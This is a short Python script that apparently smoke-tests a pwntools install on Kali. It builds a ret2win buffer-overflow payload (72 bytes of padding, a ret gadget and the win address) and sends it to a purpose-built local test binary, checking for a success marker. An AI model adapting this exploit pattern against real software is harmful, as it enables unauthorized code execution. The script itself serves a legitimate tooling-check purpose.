#!/usr/bin/env python3
"""Local-only Pwn toolchain smoke test. Run inside Kali with the Pwn venv Python."""

from __future__ import annotations

import os
import sys

from pwn import ELF, ROP, context, p64, process


BINARY = os.environ.get("PWN_SMOKE_BIN", "/opt/gwcc-pwn-smoke/pwn_smoke")


def main() -> None:
    context.log_level = "error"
    elf = ELF(BINARY, checksec=False)
    assert elf.arch == "amd64", elf.arch
    assert "win" in elf.symbols, "win symbol missing"
    assert "main" in elf.symbols, "main symbol missing"
    rop = ROP(elf)
    ret = rop.find_gadget(["ret"])
    assert ret is not None, "ret gadget missing"

    # buffer[64] + saved RBP(8) = 72 bytes before the saved return address.
    payload = b"A" * 72 + p64(ret.address) + p64(elf.symbols["win"])
    io = process([BINARY])
    banner = io.recvuntil(b"PWN_SMOKE_INPUT\n", timeout=3)
    assert b"PWN_SMOKE_INPUT" in banner, banner
    io.send(payload)
    result = io.recvall(timeout=3)
    io.close()
    assert b"PWN_SMOKE_WIN" in result, result
    print(f"PWNTOOLS_RET2WIN_OK win={hex(elf.symbols['win'])} ret={hex(ret.address)}")


if __name__ == "__main__":
    try:
        main()
    except Exception as exc:
        print(f"PWNTOOLS_SMOKE_FAIL: {type(exc).__name__}: {exc}", file=sys.stderr)
        raise
